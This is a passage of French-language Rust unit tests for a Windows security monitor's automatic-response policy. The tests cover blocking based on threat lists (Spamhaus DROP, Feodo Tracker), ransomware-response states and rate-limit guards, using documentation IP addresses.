        for ip in ["203.0.113.5", "198.51.100.7", "2001:db8:1::5", "2001:db8:2::7"] {
            assert!(!bloquee(&m, ip), "{source}, {ip} : alerte seule");
            assert!(!m.permet_blocage_auto(ip), "{source}, {ip} : ne garde pas un blocage");
        }
    }
    assert_eq!(crate::menaces::listes_haute_test("FireHOL niveau 1"), true, "la confiance haute reste pour l'affichage");
}

#[test]
fn politique_spamhaus_feodo_niveau_3() {
    use crate::menaces::menaces_sources_test as listes;
    use crate::tests::blocage_automatique;
    let mut noms: Vec<_> = crate::menaces::sources_auto_test();
    noms.sort();
    assert_eq!(noms, vec![("Feodo Tracker (C2 botnets)", true, true), ("Spamhaus DROP (IPv4)", true, true), ("Spamhaus DROP (IPv6)", true, true)]);
    for source in ["Feodo Tracker (C2 botnets)", "Spamhaus DROP (IPv4)", "Spamhaus DROP (IPv6)"] {
        let m = listes(&[("203.0.113.5", source), ("198.51.100.0/24", source), ("2001:db8:1::5", source), ("2001:db8:2::/48", source)]);
        for ip in ["203.0.113.5", "198.51.100.7", "2001:db8:1::5", "2001:db8:2::7"] {
            assert!(blocage_automatique(&m.chercher_ip(ip).expect("listée"), true, false, false), "{source}, {ip}");
            assert!(m.permet_blocage_auto(ip), "{source}, {ip}");
        }
    }
}

/// Une adresse de plusieurs listes garde le niveau 3, dans les deux ordres et sous toutes les formes
#[test]
fn politique_niveau_3_prime_sur_les_autres_listes() {
    use crate::menaces::menaces_sources_test as listes;
    const AUTO: &str = "Feodo Tracker (C2 botnets)";
    const HAUTE: &str = "FireHOL niveau 1";
    const REP: &str = "CINS Army";
    for autre in [HAUTE, REP] {
        for (a, b) in [(AUTO, autre), (autre, AUTO)] {
            let m = listes(&[("203.0.113.5", a), ("203.0.113.5", b)]);
            let c = m.chercher_ip("203.0.113.5").unwrap();
            assert!(c.auto && c.source == AUTO, "exacte, ordre {a} puis {b} : {}", c.source);
            let m = listes(&[("2001:db8::5", a), ("2001:db8::5", b)]);
            assert!(m.chercher_ip("2001:db8::5").unwrap().auto, "IPv6 exacte, ordre {a} puis {b}");
            let m = listes(&[("2001:db8::/32", a), ("2001:db8::/48", b)]);
            assert!(m.chercher_ip("2001:db8::5").unwrap().auto, "réseaux IPv6, ordre {a} puis {b}");
            let m = listes(&[("198.51.100.0/24", a), ("198.51.100.0/25", b)]);
            let c = m.chercher_ip("198.51.100.7").unwrap();
            assert!(c.auto, "plages recouvertes, ordre {a} puis {b}");
            assert!(!listes(&[("198.51.100.0/24", autre)]).chercher_ip("198.51.100.7").unwrap().auto, "{autre} seule");
        }
        // Formes croisées : exacte d'un côté, plage de l'autre
        let m = listes(&[("198.51.100.0/24", AUTO), ("198.51.100.7", autre)]);
        assert!(m.chercher_ip("198.51.100.7").unwrap().auto, "plage du niveau 3, exacte de {autre}");
        let m = listes(&[("198.51.100.7", AUTO), ("198.51.100.0/24", autre)]);
        assert!(m.chercher_ip("198.51.100.7").unwrap().auto, "exacte du niveau 3, plage de {autre}");
        assert!(!m.chercher_ip("198.51.100.8").unwrap().auto, "voisine, couverte par {autre} seule");
        let m = listes(&[("2001:db8::/32", AUTO), ("2001:db8::5", autre)]);
        assert!(m.chercher_ip("2001:db8::5").unwrap().auto, "réseau IPv6 du niveau 3, exacte de {autre}");
        let m = listes(&[("2001:db8::5", AUTO), ("2001:db8::/32", autre)]);
        assert!(m.chercher_ip("2001:db8::5").unwrap().auto, "exacte IPv6 du niveau 3, réseau de {autre}");
        assert!(!m.chercher_ip("2001:db8::6").unwrap().auto, "voisine IPv6, couverte par {autre} seule");
    }
    // Plages voisines : la fusion ne doit pas étendre le niveau 3 à une plage d'une autre liste
    let m = listes(&[("198.51.100.0/25", AUTO), ("198.51.100.128/25", HAUTE)]);
    assert!(m.chercher_ip("198.51.100.1").unwrap().auto);
    assert!(!m.chercher_ip("198.51.100.200").unwrap().auto, "plage voisine, hors du niveau 3");
    // Rangs inchangés entre les autres listes : la confiance haute passe devant la réputation
    for (a, b) in [(HAUTE, REP), (REP, HAUTE)] {
        let c = listes(&[("203.0.113.5", a), ("203.0.113.5", b)]).chercher_ip("203.0.113.5").unwrap();
        assert!(c.haute && !c.auto && c.source == HAUTE, "ordre {a} puis {b} : {}", c.source);
    }
    let c = listes(&[("203.0.113.5", REP), ("203.0.113.0/24", HAUTE)]).chercher_ip("203.0.113.5").unwrap();
    assert!(c.haute && !c.auto, "plage haute avant exacte de réputation");
}

/// Un blocage automatique n'est gardé que par une source du niveau 3 : une liste restreinte ne le prolonge pas
#[test]
fn politique_blocage_leve_si_seule_une_autre_liste_reste() {
    use crate::menaces::menaces_sources_test as listes;
    let b = crate::commun::Blocage { type_: "parefeu".into(), cible: "203.0.113.5".into(), raison: "blocage automatique : essai".into(), date: String::new(), expire: "2099-01-01 00:00:00".into() };
    let l = [b];
    let leve = |m: &crate::menaces::Menaces| crate::moniteur::blocages_a_lever(&l, "2026-11-01 10:00:00", true, |ip| m.permet_blocage_auto(ip)).len();
    assert_eq!(leve(&listes(&[("203.0.113.5", "Feodo Tracker (C2 botnets)")])), 0, "toujours au niveau 3");
    assert_eq!(leve(&listes(&[("203.0.113.5", "FireHOL niveau 1")])), 1, "seule une liste restreinte la porte encore");
    assert_eq!(leve(&listes(&[("203.0.113.5", "FireHOL niveau 1"), ("203.0.113.5", "Feodo Tracker (C2 botnets)")])), 0, "dans les deux");
}

/// Audit de #109, S109-02 : une liste du niveau 3 absente ou rejetée ne fait pas lever les blocages des autres
#[test]
fn politique_levee_seulement_si_le_niveau_3_est_charge() {
    use crate::menaces::niveau3_complet_test as complet;
    const V4: &str = "Spamhaus DROP (IPv4)";
    const V6: &str = "Spamhaus DROP (IPv6)";
    const FEODO: &str = "Feodo Tracker (C2 botnets)";
    assert!(complet(&[(V4, 1), (V6, 1), (FEODO, 1)]));
    assert!(!complet(&[(V4, 1), (V6, 1), (FEODO, 0)]), "rejetée ou illisible : 0 entrée");
    assert!(!complet(&[(V4, 0), (V6, 1), (FEODO, 1)]));
    assert!(!complet(&[(V4, 1), (FEODO, 1)]), "absente");
    assert!(!complet(&[(V4, 1), (V6, 1), (FEODO, 0), ("FireHOL niveau 1", 9)]), "une autre liste ne la remplace pas");
    assert!(!complet(&[]));
    assert!(!crate::menaces::Menaces::default().niveau3_complet, "avant tout chargement");
    // L'appel en production, que seul le scénario de la VM exerce sinon (relecture de #109, E3)
    let s = include_str!("moniteur.rs").replace("\r\n", "\n");
    let a = s.find("fn expirer_blocages").expect("expirer_blocages");
    let corps = &s[a..a + s[a..].find("\n    }\n").expect("fin")];
    assert!(corps.contains("menaces.niveau3_complet"), "listes chargées");
    assert!(corps.contains("|ip| menaces.permet_blocage_auto(ip)"), "le niveau 3 seul garde un blocage");
    assert!(!corps.contains("is_some"));
}

/// Audit de #109, S109-01 : une liste rejetée ne laisse aucune entrée, IPv6 comprise
#[test]
fn politique_liste_rejetee_retiree_entierement() {
    use crate::menaces::{menaces_sources_test as listes, retirer_source_test as retirer};
    const FEODO: &str = "Feodo Tracker (C2 botnets)";
    const V6: &str = "Spamhaus DROP (IPv6)";
    let mut m = listes(&[("203.0.113.5", FEODO), ("2001:db8::5", FEODO), ("2001:db8:1::/48", FEODO), ("203.0.113.6", V6), ("2001:db8::6", V6), ("2001:db8:2::/48", V6)]);
    retirer(&mut m, FEODO);
    for ip in ["203.0.113.5", "2001:db8::5", "2001:db8:1::7"] {
        assert!(m.chercher_ip(ip).is_none(), "{ip} retirée avec sa source");
    }
    for ip in ["203.0.113.6", "2001:db8::6", "2001:db8:2::7"] {
        assert!(m.permet_blocage_auto(ip), "{ip} : l'autre source reste");
    }
}

/// Audit de #109 : Feodo Tracker en adresses exactes ; S109-01 : couverture IPv6 bornée
#[test]
fn listes_feodo_exactes_et_couverture_ipv6() {
    use crate::menaces::{couverture6 as c6, couverture_aberrante as ab, jeton_admis as j};
    for x in ["203.0.113.5", "203.0.113.5/32", "2001:db8::5", "2001:db8::5/128"] {
        assert!(j("ip-exacte", x), "{x}");
    }
    for x in ["8.0.0.0/8", "203.0.113.0/24", "203.0.113.4/31", "2001:db8::/48", "2001:db8::/127", "203.0.113.5/128", "2001:db8::5/32",
              "2001:db8::1.2.3.4/32", "::ffff:8.8.8.8/32", "pas-une-ip/32"] {
        assert!(!j("ip-exacte", x), "{x} : réseau écarté (S128-01 : famille lue)");
        assert!(j("ip", x) && j("spamhaus", x), "{x} : admis ailleurs");
    }
    assert_eq!(c6([64u32, 128, 100].into_iter()), 3);
    assert_eq!(c6([48u32].into_iter()), 1 << 16);
    assert_eq!(c6([16u32, 16].into_iter()), 1 << 49);
    assert!(!ab(1 << 27, (1 << 48) - 1), "aux bornes : admis");
    assert!(ab((1 << 27) + 1, 0) && ab(0, 1 << 48), "S128-02 : un seul /16 suffit");
    assert!(ab(0, c6([16u32].into_iter())));
    // Spamhaus DROP v6 réel : quelques dizaines de /29 à /48, loin de la borne ; deux /16 la dépassent
    assert!(!ab(0, c6(std::iter::repeat(29u32).take(200))));
    assert!(ab(0, c6([16u32, 17].into_iter())));
    let src = include_str!("menaces.rs").replace("\r\n", "\n");
    assert!(src.contains("format: \"ip-exacte\", url: \"https://feodotracker.abuse.ch/downloads/ipblocklist.txt\""), "Feodo en adresses exactes");
    assert!(src.contains("if !jeton_admis(s.format, &j) {") && src.contains("if couverture_aberrante(couverture, couverture6) {"), "branchés au chargement");
    assert!(src.contains("filter(|j| jeton_admis(s.format, j))"), "R1 : même filtre au contrôle avant remplacement");
}

// ------------------------------------------------------------ phase 6, PR 6.2 : point de décision et garde

/// La décision du cycle, avec le contrôle « pas encore bloquée » qui le précède
pub(crate) fn blocage_automatique(m: &crate::menaces::Correspondance, actif: bool, deja_bloquee: bool, echec: bool) -> bool {
    !deja_bloquee && matches!(crate::moniteur::decision_blocage_liste(m, actif, echec), crate::politique::Decision::Autorisee(_))
}

const S0: u64 = 1_800_000_000;

fn sans_empreinte() -> Option<String> {
    None
}

/// T-18 : états effectifs des réponses automatiques publiés dans etat.json (`ReponsesAuto`) : ce qui agirait vraiment, pas
/// seulement le réglage. Réglage coupé : « Desactive ». Leurres ou journal Sécurité non lus, aucune liste du niveau 3
/// chargée, protection du dossier en échec, table des connexions illisible : « SansEffet », jamais « Actif »
#[test]
fn t18_etats_effectifs_reponses_auto() {
    use crate::collectes::{Collecte, EtatPublie as E};
    use crate::politique::{etat_blocage_listes as bl, etat_rancongiciel as rc};
    let (a, p, i, d, n) = (E::Active, E::Partielle("x".into()), E::Indisponible("x".into()), E::Desactivee("x".into()), E::Inconnue);
    // Rançongiciel : leurres (collecte Leurres) et 4663 (collecte JournalSecurite)
    for x in [&a, &p, &i, &d, &n] {
        for y in [&a, &p, &i, &d, &n] {
            assert_eq!(rc(false, false, "conforme", x, y), "Desactive", "{x:?} {y:?}");
        }
    }
    assert_eq!(rc(true, false, "conforme", &a, &a), "Actif");
    assert_eq!(rc(true, false, "conforme", &p, &a), "Partiel", "une partie des leurres posés");
    assert_eq!(rc(true, false, "conforme", &a, &p), "Partiel");
    assert_eq!(rc(true, false, "conforme", &i, &a), "SansEffet", "aucun leurre posé");
    assert_eq!(rc(true, false, "conforme", &d, &a), "SansEffet", "mode console : leurres non posés");
    assert_eq!(rc(true, false, "conforme", &a, &i), "SansEffet", "journal Sécurité non lu : aucun 4663");
    assert_eq!(rc(true, false, "conforme", &n, &a), "NonVerifiable", "leurres pas encore posés");
    assert_eq!(rc(true, false, "conforme", &n, &i), "SansEffet", "une source indisponible l'emporte sur une source pas encore lue");
    assert_eq!(rc(true, false, "conforme", &p, &n), "NonVerifiable");
    // Blocage par les listes : politique (protection du dossier), listes du niveau 3 chargées, table des connexions
    for protection in [false, true] {
        for c in [&a, &i, &n] {
            assert_eq!(bl(false, protection, false, (3, 3), c), "Desactive");
        }
    }
    assert_eq!(bl(true, false, false, (3, 3), &a), "Actif");
    assert_eq!(bl(true, false, false, (2, 3), &a), "Partiel", "une liste du niveau 3 non chargée");
    assert_eq!(bl(true, false, false, (0, 3), &a), "SansEffet", "aucune liste chargée");
    assert_eq!(bl(true, true, false, (3, 3), &a), "SansEffet", "protection du dossier en échec : blocage refusé par la politique");
    assert_eq!(bl(true, false, false, (3, 3), &i), "SansEffet", "table des connexions illisible");
    assert_eq!(bl(true, false, false, (3, 3), &n), "NonVerifiable");
    assert_eq!(bl(true, false, false, (2, 3), &p), "Partiel");
    assert_eq!(bl(true, false, false, (0, 3), &n), "SansEffet");
    // Listes du niveau 3 : mêmes sources et même critère que niveau3_complet
    use crate::menaces::niveau3_charges;
    let s = |nom: &str, entrees: usize| crate::commun::SourceMenace { nom: nom.into(), entrees, ..Default::default() };
    assert_eq!(niveau3_charges(&[]), (0, 3));
    assert_eq!(niveau3_charges(&[s("Spamhaus DROP (IPv4)", 10), s("Spamhaus DROP (IPv6)", 0), s("Feodo Tracker (C2 botnets)", 5), s("URLhaus", 9)]), (2, 3));
    assert_eq!(niveau3_charges(&[s("Spamhaus DROP (IPv4)", 1), s("Spamhaus DROP (IPv6)", 1), s("Feodo Tracker (C2 botnets)", 1)]), (3, 3));
    // Assemblage du moniteur : réglages en vigueur, collectes de l'instantané (absente : inconnue), sans croiser les sources
    use crate::commun::Config;
    let r = |config: &Config, echec: bool, niveau3: (usize, usize), v: &[(Collecte, E, bool)]| {
        let e = crate::moniteur::etat_reponses_auto(config, echec, false, "conforme", niveau3, v);
        (e.rancongiciel, e.blocage_listes)
    };
    let defaut = Config::default();
    let vu = |l: E, j: E, c: E| vec![(Collecte::Leurres, l, false), (Collecte::JournalSecurite, j, false), (Collecte::Connexions, c, false)];
    let paire = |x: &str, y: &str| (x.to_string(), y.to_string());
    assert_eq!(r(&defaut, false, (3, 3), &vu(a.clone(), a.clone(), a.clone())), paire("Actif", "Actif"));
    assert_eq!(r(&defaut, false, (3, 3), &[]), paire("NonVerifiable", "NonVerifiable"));
    assert_eq!(r(&defaut, false, (3, 3), &vu(i.clone(), a.clone(), a.clone())), paire("SansEffet", "Actif"));
    assert_eq!(r(&defaut, false, (3, 3), &vu(a.clone(), i.clone(), a.clone())), paire("SansEffet", "Actif"));
    assert_eq!(r(&defaut, false, (3, 3), &vu(a.clone(), a.clone(), i.clone())), paire("Actif", "SansEffet"));
    assert_eq!(r(&defaut, true, (3, 3), &vu(a.clone(), a.clone(), a.clone())), paire("Actif", "SansEffet"), "D6-10 : la suspension sur leurre reste");
    assert_eq!(r(&defaut, false, (1, 3), &vu(a.clone(), a.clone(), a.clone())), paire("Actif", "Partiel"));
    let coupe = Config { reponse_auto_rancongiciel: false, blocage_auto_menaces: false, ..Config::default() };
    assert_eq!(r(&coupe, false, (3, 3), &vu(a.clone(), a.clone(), a.clone())), paire("Desactive", "Desactive"));
    // Audit de #308, S308-01 : reponses.json mal formé, toute action automatique retenue par le registre : « SansEffet »
    // pour les deux, jamais « Actif » ; réglage coupé : toujours « Desactive »
    let (premier, second) = crate::politique::passages_test(Some("{pas du json"));
    assert!(matches!(premier, crate::politique::Passage::Retenue { .. }) && matches!(second, crate::politique::Passage::Retenue { .. }), "registre illisible : action retenue");
    assert!(crate::politique::etat_initial_test(Some("{pas du json")).0, "contenu mal formé : illisible");
    let illisible = crate::politique::Empechements { contenu_illisible: true, lecture_refusee: true, protection_en_echec: true, fil_absent: true };
    let code = crate::politique::code_registre(&illisible, Some(5)).0;
    assert!(crate::politique::registre_illisible(code), "« ContenuIllisible » jamais masqué par un autre empêchement : {code}");
    for autre in ["", "LectureRefusee", "ProtectionEnEchec", "EcritureEnEchec"] {
        assert!(!crate::politique::registre_illisible(autre), "{autre}");
    }
    assert_eq!(rc(true, true, "conforme", &a, &a), "SansEffet");
    assert_eq!(bl(true, false, true, (3, 3), &a), "SansEffet");
    assert_eq!(rc(false, true, "conforme", &a, &a), "Desactive");
    assert_eq!(bl(false, false, true, (3, 3), &a), "Desactive");
    let e = crate::moniteur::etat_reponses_auto(&defaut, false, true, "conforme", (3, 3), &vu(a.clone(), a.clone(), a.clone()));
    assert_eq!((e.rancongiciel.as_str(), e.blocage_listes.as_str()), ("SansEffet", "SansEffet"));
    // Prérelecture de #308, D1 : tout 4663 exige l'audit « Système de fichiers » (baseline audit.fichiers) ; non
    // conforme : « SansEffet » ; inconnu ou pas encore évalué : « NonVerifiable » ; le blocage par les listes n'en dépend pas
    assert_eq!(rc(true, false, "non conforme", &a, &a), "SansEffet");
    assert_eq!(rc(true, false, "inconnu", &a, &a), "NonVerifiable");
    assert_eq!(rc(true, false, "", &a, &a), "NonVerifiable", "pas encore évalué depuis le démarrage");
    assert_eq!(rc(true, false, "non conforme", &n, &a), "SansEffet", "indisponible l'emporte");
    assert_eq!(rc(false, false, "non conforme", &a, &a), "Desactive");
    let e = crate::moniteur::etat_reponses_auto(&defaut, false, false, "non conforme", (3, 3), &vu(a.clone(), a.clone(), a.clone()));
    assert_eq!((e.rancongiciel.as_str(), e.blocage_listes.as_str()), ("SansEffet", "Actif"));
    let e = crate::moniteur::etat_reponses_auto(&defaut, false, false, "", (3, 3), &vu(a.clone(), a.clone(), a.clone()));
    assert_eq!(e.rancongiciel, "NonVerifiable");
    use crate::politique::source_audit_fichiers as sa;
    assert_eq!((sa("conforme"), sa("inconnu"), sa("")), (E::Active, E::Inconnue, E::Inconnue));
    assert!(matches!(sa("non conforme"), E::Indisponible(_)));
    // Règle de la baseline : la bonne sous-catégorie, notée à chaque évaluation, jamais relue de baseline.json
    let r = crate::baseline::REGLES.iter().find(|r| r.id == "audit.fichiers").expect("règle audit.fichiers");
    assert!(r.mecanismes.iter().any(|m| matches!(m, crate::baseline::Mecanisme::Audit { guid, .. } if guid.contains("0CCE921D"))));
    let bs = include_str!("baseline.rs").replace("\r\n", "\n");
    let ev = &bs[bs.find("pub fn evaluer() -> EtatBaseline {").unwrap()..];
    let ev = &ev[..ev.find("\n}\n").unwrap()];
    assert!(ev.contains("noter_audit_fichiers(regles.iter().find(|r| r.id == \"audit.fichiers\").map_or(\"inconnu\", |r| r.etat.as_str()));"));
    assert_eq!(crate::baseline::etat_audit_fichiers().is_empty() || ["conforme", "non conforme", "inconnu"].contains(&crate::baseline::etat_audit_fichiers()), true);
    // etat.json : noms lus par l'interface ; un etat.json écrit avant se relit avec des états vides
    let e = crate::commun::Etat { reponses_auto: crate::commun::EtatReponsesAuto { rancongiciel: "Actif".into(), blocage_listes: "Partiel".into() }, ..Default::default() };
    let j = serde_json::to_string(&e).unwrap();
    for attendu in [r#""ReponsesAuto":{"Rancongiciel":"Actif","BlocageListes":"Partiel"}"#, r#""Syslog":{"Actif":false,"Etat":""}"#, r#""Api":{"Actif":false,"Etat":""}"#] {
        assert!(j.contains(attendu), "{attendu}");
    }
    let ancien: crate::commun::Etat = serde_json::from_str(r#"{"Version":"4.3","Flux":[],"PaniqueEtat":"inactive"}"#).unwrap();
    assert_eq!((ancien.reponses_auto, ancien.syslog, ancien.api), Default::default());
    // Câblage dans l'écriture d'etat.json
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("let reponses_auto = etat_reponses_auto(&self.config, commun::echec_protection().is_some(), politique::registre_illisible(registre.0),\n                crate::baseline::etat_audit_fichiers(),\n                crate::menaces::niveau3_charges(&self.partage.menaces.read().unwrap().infos.sources), &collectes::instantane());"));
    let w = &m[m.find(r#"commun::ecrire("etat.json", &Etat {"#).unwrap()..];
    let w = &w[..w.find("});").unwrap()];
    assert!(w.contains("                reponses_auto,\n"), "états des réponses publiés");
    assert!(w.contains("syslog: crate::export::etat_publie(self.config.syslog.actif),"));
    assert!(w.contains("api: crate::api::etat_publie(self.config.api.actif),"));
}

#[test]
fn politique_echec_protection_refuse_les_actions_alimentees_par_fichiers() {
    use crate::politique::{decider, Action::*, Contexte, Decision::*, Declencheur::*, SourceAuto::*};
    let tout = Contexte { echec_protection: false, blocage_menaces: true, ips: true, rancongiciel: true };
    let echec = Contexte { echec_protection: true, ..tout };
    assert!(matches!(decider(BloquerIp, Automatique(Liste { niveau3: true }), &tout), Autorisee(_)));
    assert!(matches!(decider(BloquerIp, Automatique(Liste { niveau3: true }), &echec), Refusee(_)));
    assert!(matches!(decider(BloquerIp, Automatique(Ips), &tout), Autorisee(_)));
    assert!(matches!(decider(BloquerIp, Automatique(Ips), &echec), Refusee(_)));
    assert!(matches!(decider(Suspendre, Automatique(Leurre), &echec), Autorisee(_)), "D6-10 : alimentée par le journal Sécurité");
    for a in [BloquerIp, Suspendre, Reprendre, Tuer, TuerChaine, Isoler, Panique, FinPanique] {
        assert!(matches!(decider(a, Humain, &echec), Autorisee(_)), "{a:?} : un administrateur peut toujours agir");
    }
}

#[test]
fn politique_automatique_seulement_dans_les_cas_ecrits() {
    use crate::politique::{decider, Action::*, Contexte, Decision::*, Declencheur::*, SourceAuto::*};
    let tout = Contexte { echec_protection: false, blocage_menaces: true, ips: true, rancongiciel: true };
    assert!(matches!(decider(BloquerIp, Automatique(Liste { niveau3: false }), &tout), AlerteSeulement(_)));
    let sans = Contexte::default();
    assert!(matches!(decider(BloquerIp, Automatique(Liste { niveau3: true }), &sans), AlerteSeulement(_)), "réglage désactivé");
    assert!(matches!(decider(BloquerIp, Automatique(Ips), &sans), AlerteSeulement(_)), "IPS désactivé par défaut");
    assert!(matches!(decider(Suspendre, Automatique(Leurre), &sans), AlerteSeulement(_)));
    // D6-9 : aucune action irréversible ni nouvelle en automatique, quelle que soit la source
    for source in [Liste { niveau3: true }, Ips, Leurre] {
        for a in [Tuer, TuerChaine, Isoler, Panique, FinPanique, Reprendre] {
            assert!(matches!(decider(a, Automatique(source), &tout), Refusee(_)), "{a:?}, {source:?}");
        }
    }
    assert!(matches!(decider(Suspendre, Automatique(Ips), &tout), Refusee(_)));
    assert!(matches!(decider(Suspendre, Automatique(Liste { niveau3: true }), &tout), Refusee(_)));
    assert!(matches!(decider(BloquerIp, Automatique(Leurre), &tout), Refusee(_)));
}

#[test]
fn garde_trois_par_cible_puis_alerte() {
    use crate::politique::{Genre::*, Historique, Passage};
    let mut h = Historique::default();
    // Espacées : le plafond horaire ne joue pas
    for i in 0..3 {
        let t = S0 + i * 4000;
        assert_eq!(h.examiner(Suspension, r"C:\Mal.exe", t, &mut sans_empreinte), Passage::Passe, "{i}");
        h.noter(Suspension, r"C:\Mal.exe", t);
    }
    let t = S0 + 3 * 4000;
    let Passage::Retenue { alerte: Some(a), .. } = h.examiner(Suspension, r"c:\mal.EXE", t, &mut sans_empreinte) else { panic!("4e : retenue et alerte, sans tenir compte de la casse") };
    assert!(a.contains("boucle"), "{a}");
    assert!(matches!(h.examiner(Suspension, r"C:\Mal.exe", t + 60, &mut sans_empreinte), Passage::Retenue { alerte: None, .. }), "une seule alerte");
    assert_eq!(h.examiner(Suspension, r"C:\Autre.exe", t, &mut sans_empreinte), Passage::Passe, "une autre cible");
    assert_eq!(h.examiner(BlocageListe, r"C:\Mal.exe", t, &mut sans_empreinte), Passage::Passe, "un autre genre");
    // La fenêtre glisse : 24 h après les premières, la cible repasse, et une nouvelle boucle se signale de nouveau
    assert_eq!(h.examiner(Suspension, r"C:\Mal.exe", S0 + 86_400 + 1, &mut sans_empreinte), Passage::Passe);
    for (i, t) in [S0 + 200_000, S0 + 204_000, S0 + 208_000].iter().enumerate() {
        assert_eq!(h.examiner(Suspension, r"C:\Mal.exe", *t, &mut sans_empreinte), Passage::Passe, "{i}");
        h.noter(Suspension, r"C:\Mal.exe", *t);
    }
    assert!(matches!(h.examiner(Suspension, r"C:\Mal.exe", S0 + 212_000, &mut sans_empreinte), Passage::Retenue { alerte: Some(_), .. }), "plus de 24 h après la première alerte");
}

#[test]
fn garde_plafond_global_suspend_une_heure() {
    use crate::politique::{Genre::*, Historique, Passage};
    let genre = BlocageListe;
    let mut h = Historique::default();
    for i in 0..30usize {
        let c = format!("c{i}");
        assert_eq!(h.examiner(genre, &c, S0 + i as u64, &mut sans_empreinte), Passage::Passe, "{i}");
        h.noter(genre, &c, S0 + i as u64);
    }
    let t = S0 + 30;
    assert!(matches!(h.examiner(genre, "suivante", t, &mut sans_empreinte), Passage::Retenue { alerte: Some(_), .. }), "au plafond");
    assert!(matches!(h.examiner(genre, "autre", t + 1, &mut sans_empreinte), Passage::Retenue { alerte: None, .. }), "une seule alerte");
    assert!(matches!(h.examiner(genre, "autre", t + 3599, &mut sans_empreinte), Passage::Retenue { .. }), "encore en pause");
    assert_eq!(h.examiner(genre, "autre", t + 3600, &mut sans_empreinte), Passage::Passe, "une heure après");
    assert_eq!(h.examiner(Suspension, "autre", t + 1, &mut sans_empreinte), Passage::Passe, "la pause ne touche pas les suspensions");
    assert_eq!(h.examiner(BlocageIps, "autre", t + 1, &mut sans_empreinte), Passage::Passe, "ni l'IPS");
}

/// Décision du mainteneur (audit de #110, S110-01) : aucun plafond global sur les suspensions, un programme jetable ne doit
/// pas pouvoir retirer sa place à un rançongiciel. Seul le seuil par programme demeure
#[test]
fn garde_suspensions_sans_plafond_global() {
    use crate::politique::{Genre::*, Historique, Passage};
    let mut h = Historique::default();
    for i in 0..200u64 {
        let c = format!(r"C:\jetable{i}.exe");
        assert_eq!(h.examiner(Suspension, &c, S0 + i, &mut sans_empreinte), Passage::Passe, "{i}");
        h.noter(Suspension, &c, S0 + i);
    }
    assert_eq!(h.examiner(Suspension, r"C:\rancon.exe", S0 + 200, &mut sans_empreinte), Passage::Passe);
}

#[test]
fn garde_ips_cinquante_adresses_par_heure() {
    use crate::politique::{Genre::*, Historique, Passage};
    let mut h = Historique::default();
    for i in 0..50u64 {
        let c = format!("203.0.113.{i}");
        assert_eq!(h.examiner(BlocageIps, &c, S0 + i, &mut sans_empreinte), Passage::Passe, "{i}");
        h.noter(BlocageIps, &c, S0 + i);
    }
    assert!(matches!(h.examiner(BlocageIps, "198.51.100.1", S0 + 50, &mut sans_empreinte), Passage::Retenue { alerte: Some(_), .. }), "51e adresse");
    assert!(matches!(h.examiner(BlocageIps, "198.51.100.2", S0 + 51, &mut sans_empreinte), Passage::Retenue { alerte: None, .. }), "une alerte par heure");
    assert_eq!(h.examiner(BlocageIps, "203.0.113.1", S0 + 52, &mut sans_empreinte), Passage::Passe, "adresse déjà comptée");
    assert_eq!(h.examiner(BlocageListe, "198.51.100.1", S0 + 52, &mut sans_empreinte), Passage::Passe, "compteur à part des listes");
    assert_eq!(h.examiner(BlocageIps, "198.51.100.3", S0 + 3700, &mut sans_empreinte), Passage::Passe, "la fenêtre glisse");
}

#[test]
fn garde_decision_humaine_prime_sept_jours() {
    use crate::politique::{Genre::*, Historique, Passage};
    let mut h = Historique::default();
    h.decision_humaine("203.0.113.5", None, S0);
    assert!(matches!(h.examiner(BlocageListe, "203.0.113.5", S0 + 1, &mut sans_empreinte), Passage::Retenue { alerte: None, .. }));
    assert!(matches!(h.examiner(BlocageIps, "203.0.113.5", S0 + 604_799, &mut sans_empreinte), Passage::Retenue { .. }));
    assert_eq!(h.examiner(BlocageListe, "203.0.113.5", S0 + 604_800, &mut sans_empreinte), Passage::Passe, "7 jours après");
    assert_eq!(h.examiner(BlocageListe, "203.0.113.6", S0 + 1, &mut sans_empreinte), Passage::Passe);
    // Programme : le même fichier seulement (D6-2)
    h.decision_humaine(r"C:\Prog.exe", Some("aa".into()), S0);
    let mut meme = || Some("aa".to_string());
    let mut autre = || Some("bb".to_string());
    assert!(matches!(h.examiner(Suspension, r"c:\prog.exe", S0 + 1, &mut meme), Passage::Retenue { .. }));
    assert_eq!(h.examiner(Suspension, r"C:\Prog.exe", S0 + 1, &mut autre), Passage::Passe, "fichier remplacé");
    assert_eq!(h.examiner(Suspension, r"C:\Prog.exe", S0 + 1, &mut sans_empreinte), Passage::Passe, "empreinte illisible : pas d'exception");
    // L'empreinte n'est lue que si une décision porte sur ce chemin
    let mut lue = false;
    let _ = h.examiner(Suspension, r"C:\Sans.exe", S0 + 1, &mut || { lue = true; None });
    assert!(!lue);
    // Une nouvelle décision remplace l'ancienne
    h.decision_humaine(r"C:\Prog.exe", Some("bb".into()), S0 + 2);
    assert_eq!(h.humaines.iter().filter(|x| x.cible == r"c:\prog.exe").count(), 1);
    assert!(matches!(h.examiner(Suspension, r"C:\Prog.exe", S0 + 3, &mut autre), Passage::Retenue { .. }));
}

#[test]
fn garde_historique_borne() {
    use crate::politique::{Genre::*, Historique};
    let mut h = Historique::default();
    for i in 0..5000u64 {
        h.noter(BlocageListe, &format!("c{i}"), S0 + i);
    }
    assert!(h.traces.len() <= 2000, "{}", h.traces.len());
    for i in 0..1000u64 {
        h.decision_humaine(&format!("d{i}"), None, S0);
    }
    assert!(h.humaines.len() <= 500, "{}", h.humaines.len());
    // Une trace de blocage part après 24 h, une trace de suspension reste 7 jours
    let mut h = Historique::default();
    h.noter(BlocageListe, "b", S0);
    h.noter(Suspension, r"C:\P.exe", S0);
    h.noter(BlocageListe, "c", S0 + 86_401);
    assert!(!h.traces.iter().any(|x| x.cible == "b"));
    assert!(h.suspendu_automatiquement(r"c:\p.exe", S0 + 604_799));
    assert!(!h.suspendu_automatiquement(r"c:\p.exe", S0 + 604_800));
    assert!(!h.suspendu_automatiquement(r"c:\autre.exe", S0 + 1));
    // Une trace de blocage ne compte pas pour une reprise
    let mut h = Historique::default();
    h.noter(BlocageListe, r"c:\p.exe", S0);
    assert!(!h.suspendu_automatiquement(r"c:\p.exe", S0 + 1));
}

/// Historique illisible : aucune action automatique. Protection en échec : la lecture refusée ne dit rien du fichier
#[test]
fn garde_historique_illisible_echec_ferme() {
    use crate::politique::{etat_initial_test as e, passages_test as p, Historique, Passage};
    assert_eq!(e(None), (false, 0), "fichier absent, tenu ouvert, ou protection en échec : la réponse reste (S110-03, D6-10)");
